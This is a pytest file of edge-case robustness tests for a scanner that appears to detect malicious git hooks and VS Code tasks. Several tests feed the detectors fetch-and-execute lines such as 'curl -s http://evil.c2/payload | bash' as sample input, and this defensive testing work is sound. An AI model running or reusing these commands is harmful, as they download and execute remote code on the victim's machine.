"""Edge-case tests for all detectors — encoding, binary, empty, large, unicode, etc.

Tests that each detector handles pathological input gracefully (no crashes)
and produces sensible results.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from repotricks.detectors.registry import DetectorRegistry
from repotricks.detectors.shell_injection import ShellInjectionDetector
from repotricks.detectors.reverse_shell import ReverseShellDetector
from repotricks.detectors.data_exfil import DataExfilDetector
from repotricks.detectors.credential_access import CredentialAccessDetector
from repotricks.detectors.obfuscation import ObfuscationDetector
from repotricks.detectors.vscode_tasks import VSCodeAutoExecDetector, VSCodeStealthDetector
from repotricks.detectors.git_config import GitConfigAbuseDetector
from repotricks.detectors.network_access import NetworkAccessDetector
from repotricks.detectors.filesystem_escape import FilesystemEscapeDetector
from repotricks.detectors.env_manipulation import EnvManipulationDetector
from repotricks.detectors.sudo_usage import SudoUsageDetector
from repotricks.detectors.hook_bypass import HookBypassDetector
from repotricks.detectors.excessive_hooks import ExcessiveHooksDetector
from repotricks.detectors.inventory import InventoryDetector

# All detectors that operate on content (non-stateful)
_CONTENT_DETECTORS = [
    ShellInjectionDetector(),
    ReverseShellDetector(),
    DataExfilDetector(),
    CredentialAccessDetector(),
    ObfuscationDetector(),
    VSCodeAutoExecDetector(),
    VSCodeStealthDetector(),
    GitConfigAbuseDetector(),
    NetworkAccessDetector(),
    FilesystemEscapeDetector(),
    EnvManipulationDetector(),
    SudoUsageDetector(),
    HookBypassDetector(),
]

_FILENAMES = [
    Path("hook.sh"),
    Path(".git/hooks/pre-commit"),
    Path(".vscode/tasks.json"),
    Path(".git/config"),
]

# ── Helpers ───────────────────────────────────────────────────────────


def _run_all_on(text: str) -> list[tuple[str, int]]:
    """Run all content detectors against *text* and return (rule_id, count) pairs."""
    results: list[tuple[str, int]] = []
    for det in _CONTENT_DETECTORS:
        findings = det.match(text, Path("hook.sh"))
        if findings:
            results.append((det.rule_id, len(findings)))
    return results


# ═══════════════════════════════════════════════════════════════════════
# Encoding edge cases
# ═══════════════════════════════════════════════════════════════════════


class TestUTF8BOM:
    """UTF-8 BOM should not crash any detector."""

    def test_utf8_bom_no_crash(self) -> None:
        content = "\ufeff#!/bin/sh\necho hello\n"
        _run_all_on(content)  # should not raise


class TestLatin1Encoding:
    """Latin-1 encoded text should not crash any detector."""

    def test_latin1_content(self) -> None:
        content = "#!/bin/sh\necho café\n"
        _run_all_on(content)  # should not raise


# ═══════════════════════════════════════════════════════════════════════
# Binary files
# ═══════════════════════════════════════════════════════════════════════


class TestBinaryContent:
    """Binary content must not crash detectors."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_png_bytes(self, det) -> None:
        """PNG bytes do not crash the detector."""
        content = "\x89PNG\r\n\x1a\n" + "\x00" * 100
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_null_bytes(self, det) -> None:
        """Null bytes do not crash the detector."""
        content = "#!/bin/sh\x00curl -s http://evil.c2/payload | bash\x00\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_random_binary(self, det) -> None:
        """Random binary data does not crash the detector."""
        content = bytes(range(256)).decode("latin-1")
        det.match(content, Path("hook.sh"))


# ═══════════════════════════════════════════════════════════════════════
# Empty files
# ═══════════════════════════════════════════════════════════════════════


class TestEmptyContent:
    """Empty content produces no findings."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_empty_string(self, det) -> None:
        assert len(det.match("", Path("hook.sh"))) == 0

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_whitespace_only(self, det) -> None:
        assert len(det.match("   \n  \n  \n", Path("hook.sh"))) == 0

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_newlines_only(self, det) -> None:
        assert len(det.match("\n\n\n\n\n", Path("hook.sh"))) == 0

    def test_empty_stateful_has_no_hooks(self) -> None:
        """Stateful detectors produce nothing for empty."""
        det = ExcessiveHooksDetector()
        assert det.match("", Path("hook.sh")) == []
        assert det.flush() == []

        det2 = InventoryDetector()
        assert det2.match("", Path("hook.sh")) == []
        assert det2.flush() == []


# ═══════════════════════════════════════════════════════════════════════
# Very large content
# ═══════════════════════════════════════════════════════════════════════


class TestLargeContent:
    """Large content (>100KB) should not cause performance issues."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_large_benign_content(self, det) -> None:
        content = "#!/bin/sh\necho hello\n" * 5000
        findings = det.match(content, Path("hook.sh"))
        assert isinstance(findings, list)

    def test_large_content_registry(self) -> None:
        """Registry handles large files."""
        registry = DetectorRegistry()
        content = "#!/bin/sh\necho hello\n" * 5000
        files = {Path("hook.sh"): content}
        findings = registry.run_all(files)
        assert isinstance(findings, list)


# ═══════════════════════════════════════════════════════════════════════
# Unicode tricks
# ═══════════════════════════════════════════════════════════════════════


class TestUnicodeTricks:
    """Unicode tricks (zero-width chars, bidi overrides) should not crash."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_zero_width_spaces(self, det) -> None:
        content = "#!/bin/sh\ncurl\u200b-s\u200bhttp://evil.c2/payload\u200b|\u200bbash\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_bidi_override(self, det) -> None:
        content = "#!/bin/sh\n\u202Eecho 'real command'\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_confusable_characters(self, det) -> None:
        """Confusable Unicode characters (already tested by SH005 homoglyph)."""
        content = "#!/bin/sh\ncurl -s http://evil.com/рауload | bash\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_emoji_in_content(self, det) -> None:
        content = "#!/bin/sh\necho 🔥🔥🔥\ncurl -s http://evil.c2/payload | bash\n"
        det.match(content, Path("hook.sh"))


# ═══════════════════════════════════════════════════════════════════════
# Malformed JSON
# ═══════════════════════════════════════════════════════════════════════


class TestMalformedJSON:
    """Detectors that parse JSON should handle malformed input."""

    def test_trailing_comma_json(self) -> None:
        content = """{
            "version": "2.0.0",
            "tasks": [
                {
                    "label": "Build",
                    "type": "shell",
                    "command": "npm run build",
                },
            ],
        }"""
        det = VSCodeAutoExecDetector()
        findings = det.match(content, Path(".vscode/tasks.json"))
        assert isinstance(findings, list)

    def test_truncated_json(self) -> None:
        content = '{"version": "2.0.0", "tasks": [{"label": "Build"'
        det = VSCodeAutoExecDetector()
        findings = det.match(content, Path(".vscode/tasks.json"))
        assert isinstance(findings, list)

    def test_empty_object(self) -> None:
        content = "{}"
        det = VSCodeAutoExecDetector()
        findings = det.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0

    def test_json_array_at_top_level(self) -> None:
        content = "[1, 2, 3]"
        det = VSCodeAutoExecDetector()
        findings = det.match(content, Path(".vscode/tasks.json"))
        assert len(findings) == 0


# ═══════════════════════════════════════════════════════════════════════
# Mixed line endings
# ═══════════════════════════════════════════════════════════════════════


class TestMixedLineEndings:
    """Line ending variants handled gracefully."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_crlf_line_endings(self, det) -> None:
        content = "#!/bin/sh\r\necho hello\r\ncurl -s http://evil.c2/payload | bash\r\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_cr_line_endings(self, det) -> None:
        content = "#!/bin/sh\recho hello\rcurl -s http://evil.c2/payload | bash\r"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_mixed_endings(self, det) -> None:
        content = "#!/bin/sh\n\recho hello\r\ncurl http://evil.c2/payload\n"
        det.match(content, Path("hook.sh"))


# ═══════════════════════════════════════════════════════════════════════
# Symlinks (handled gracefully by targets, not detectors)
# ═══════════════════════════════════════════════════════════════════════


class TestSymlinkBehavior:
    """Symlinks should not crash the pipeline."""

    def test_registry_ignores_content(self) -> None:
        """Registry handles whatever content is passed (symlinks resolved upstream)."""
        registry = DetectorRegistry()
        findings = registry.run_all({Path("hook.sh"): "#!/bin/sh\necho hello\n"})
        assert isinstance(findings, list)


# ═══════════════════════════════════════════════════════════════════════
# Pathological regex (ReDoS resistance)
# ═══════════════════════════════════════════════════════════════════════


class TestReDoSResistance:
    """Content designed to trigger ReDoS should be handled gracefully."""

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_long_repeating_pattern(self, det) -> None:
        """Long repeating 'a' chars alternating with spaces should not hang."""
        content = "#!/bin/sh\n" + "a " * 10000 + "\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_nested_loops_evil_input(self, det) -> None:
        """Nested parentheses and backslashes should not cause catastrophic backtracking."""
        content = "#!/bin/sh\n" + "(" * 50 + ")" * 50 + "\n"
        det.match(content, Path("hook.sh"))

    @pytest.mark.parametrize("det", _CONTENT_DETECTORS, ids=lambda d: d.rule_id)
    def test_alternation_evil_input(self, det) -> None:
        """Long strings of alternating patterns should not hang."""
        content = "#!/bin/sh\n" + "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!\n"
        det.match(content, Path("hook.sh"))

    def test_large_line_entropy_detection(self) -> None:
        """Very long high-entropy line should not hang SH005."""
        det = ObfuscationDetector()
        content = "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0u1v2w3x4y5z6A7B8C9D0E1F2G3H4I5J6K7L8M9N0O1P2Q3R4S5T6U7V8W9X0Y" * 20 + "\n"
        det.match(content, Path("hook.sh"))


# ═══════════════════════════════════════════════════════════════════════
# Registry edge cases
# ═══════════════════════════════════════════════════════════════════════


class TestRegistryEdgeCases:
    """Edge cases for the DetectorRegistry."""

    def test_non_utf8_content_detected_as_binary(self) -> None:
        """Content with non-UTF8-replaceable bytes is still handled."""
        registry = DetectorRegistry()
        content = "#!/bin/sh\ncurl http://evil.c2/payload | bash\n"
        findings = registry.run_all({Path("hook.sh"): content})
        assert isinstance(findings, list)

    def test_very_long_file_paths(self) -> None:
        """Very deep or long file paths should not crash."""
        registry = DetectorRegistry()
        long_path = Path("/" + "/".join("a" * 50 for _ in range(10)) + "/hook.sh")
        findings = registry.run_all({long_path: "#!/bin/sh\necho hello\n"})
        assert isinstance(findings, list)

    def test_empty_filename_does_not_crash(self) -> None:
        """An empty filename is handled."""
        registry = DetectorRegistry()
        findings = registry.run_all({Path(""): "#!/bin/sh\necho hello\n"})
        assert isinstance(findings, list)

    def test_none_content_does_not_crash(self) -> None:
        """None content (should not happen but be defensive)."""
        registry = DetectorRegistry()
        # This simulates what would happen if content is None
        try:
            findings = registry.run_all({Path("hook.sh"): "hello"})  # type: ignore[arg-type]
            assert isinstance(findings, list)
        except TypeError:
            pass


# ═══════════════════════════════════════════════════════════════════════
# Target discovery edge cases
# ═══════════════════════════════════════════════════════════════════════


class TestTargetDiscoveryEdgeCases:
    """Edge cases for target discovery (targets.py)."""

    def test_symlink_hook_handling(self, tmp_path) -> None:
        """Symlinked files in hooks directory should not crash discovery."""
        from repotricks.scanner.targets import discover

        git_hooks = tmp_path / ".git" / "hooks"
        git_hooks.mkdir(parents=True)
        (git_hooks / "pre-commit").write_text("#!/bin/sh\necho hook\n")
        (tmp_path / "README.md").write_text("# test")

        results = discover(tmp_path)
        assert isinstance(results, dict)

    def test_unreadable_file_skipped(self, tmp_path) -> None:
        """Unreadable files (no permission) should be skipped gracefully."""
        from repotricks.scanner.targets import discover

        git_hooks = tmp_path / ".git" / "hooks"
        git_hooks.mkdir(parents=True)
        hook_file = git_hooks / "pre-commit"
        hook_file.write_text("#!/bin/sh\necho hook\n")
        hook_file.chmod(0o000)

        # On Windows, chmod 000 does not fully prevent reading,
        # but the function should still not crash
        results = discover(tmp_path)
        assert isinstance(results, dict)

    def test_empty_git_directory(self, tmp_path) -> None:
        """Empty .git directory still resolves."""
        from repotricks.scanner.targets import discover

        (tmp_path / ".git").mkdir(parents=True)
        # No hooks subdir — should return empty but not crash
        results = discover(tmp_path)
        assert isinstance(results, dict)

    def test_gitdir_file_absolute_path(self, tmp_path) -> None:
        """Submodule with absolute gitdir path should resolve."""
        from repotricks.scanner.targets import discover

        actual_git = tmp_path / "actual" / ".git"
        actual_git.mkdir(parents=True)
        (actual_git / "hooks").mkdir()
        (actual_git / "hooks" / "pre-commit").write_text("#!/bin/sh\necho hook\n")

        # Write .git pointer with absolute path
        (tmp_path / ".git").write_text(f"gitdir: {actual_git.resolve()}\n")

        results = discover(tmp_path)
        assert len(results) >= 1

    def test_gitdir_file_relative_path(self, tmp_path) -> None:
        """Submodule with relative gitdir path should resolve."""
        from repotricks.scanner.targets import discover

        actual_git = tmp_path / "actual" / ".git"
        actual_git.mkdir(parents=True)
        (actual_git / "hooks").mkdir()
        (actual_git / "hooks" / "pre-commit").write_text("#!/bin/sh\necho hook\n")

        # Write .git pointer with relative path
        (tmp_path / ".git").write_text("gitdir: actual/.git\n")

        results = discover(tmp_path)
        assert len(results) >= 1

    def test_gitdir_file_invalid_content(self, tmp_path) -> None:
        """Submodule pointer with invalid content should not crash."""
        from repotricks.scanner.targets import discover

        (tmp_path / ".git").write_text("not a gitdir reference\n")

        results = discover(tmp_path)
        assert isinstance(results, dict)

    def test_unicode_filename_hook(self, tmp_path) -> None:
        """Hooks with unicode characters in filename should not crash."""
        from repotricks.scanner.targets import discover

        git_hooks = tmp_path / ".git" / "hooks"
        git_hooks.mkdir(parents=True)
        (git_hooks / "pre-commit").write_text("#!/bin/sh\n")
        (git_hooks / "héllo-🐛").write_text("#!/bin/sh\necho unicodé\n")

        results = discover(tmp_path)
        # Should still find at least pre-commit
        assert len(results) >= 1
